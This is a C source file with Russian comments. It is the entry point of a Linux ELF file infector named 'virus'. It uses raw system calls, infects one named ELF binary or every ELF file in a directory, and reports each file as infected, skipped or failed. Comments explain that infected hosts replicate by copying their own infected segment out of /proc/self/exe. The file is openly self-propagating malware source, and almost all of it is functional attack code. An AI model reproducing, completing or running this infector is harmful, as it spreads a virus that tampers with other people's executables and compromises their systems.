/*
 * util.c — точка входа утилиты-инфектора `virus`.
 *
 * Freestanding: _start читает argc/argv со стека (сист. V DSО не нужен),
 * работает через raw-системные вызовы. Утилита и заражённый хост исполняют
 * ОДИН И ТОТ ЖЕ код инфекции (virus.c), различие лишь в источнике donor-блоба:
 * утилита несёт его в себе (blob.bin, зашитый линкером), хост — вырезает
 * собственный заражённый сегмент из /proc/self/exe.
 *
 * Использование:
 *   virus <elf-file>   — заразить один файл
 *   virus <dir>        — заразить все ELF в каталоге
 */
#include "vlib.h"

extern int v_infect_file(const char *path);
extern int v_infect_dir(const char *dir);

static const char s_usage[] = "usage: virus <elf-file|dir>\n";
static const char s_ok[]    = "[infector] infected: ";
static const char s_skip[]  = "[infector] skipped (not suitable / already infected): ";
static const char s_fail[]  = "[infector] FAILED: ";
static const char s_nl[]    = "\n";
static const char s_dir1[]  = "[infector] directory processed, infected ";
static const char s_dir2[]  = " file(s)\n";

static void v_report(const char *prefix, const char *path)
{
    v_puts(prefix);
    v_puts(path);
    v_puts(s_nl);
}

/*
 * _start: naked-функция — gcc не вставляет пролог, поэтому %rsp ещё
 * указывает на начальный стек процесса (argc, argv[]...). Сразу уходим
 * в v_start с этим указателем.
 */
__attribute__((naked)) void _start(void)
{
    __asm__ volatile(
        "mov %rsp, %rdi\n\t"
        "call v_start\n\t"
        "hlt\n\t");
}

void v_start(unsigned long *sp)
{
    long argc = (long)sp[0];
    char **argv = (char **)(sp + 1);
    long rc = 1;

    if (argc < 2) {
        v_puts(s_usage);
        v_exit(1);
    }

    /* каталог? */
    v_i64 fd = v_opendir(argv[1]);
    if (fd >= 0) {
        v_close(fd);
        int n = v_infect_dir(argv[1]);
        v_puts(s_dir1);
        if (n >= 0) v_putu64((v_u64)n);
        else v_puts("?");
        v_puts(s_dir2);
        rc = (n > 0) ? 0 : 1;
    } else {
        int r = v_infect_file(argv[1]);
        if (r == 1)      { v_report(s_ok, argv[1]);   rc = 0; }
        else if (r == 2) { v_report(s_skip, argv[1]); rc = 0; }
        else             { v_report(s_fail, argv[1]); rc = 1; }
    }

    v_exit(rc);
}
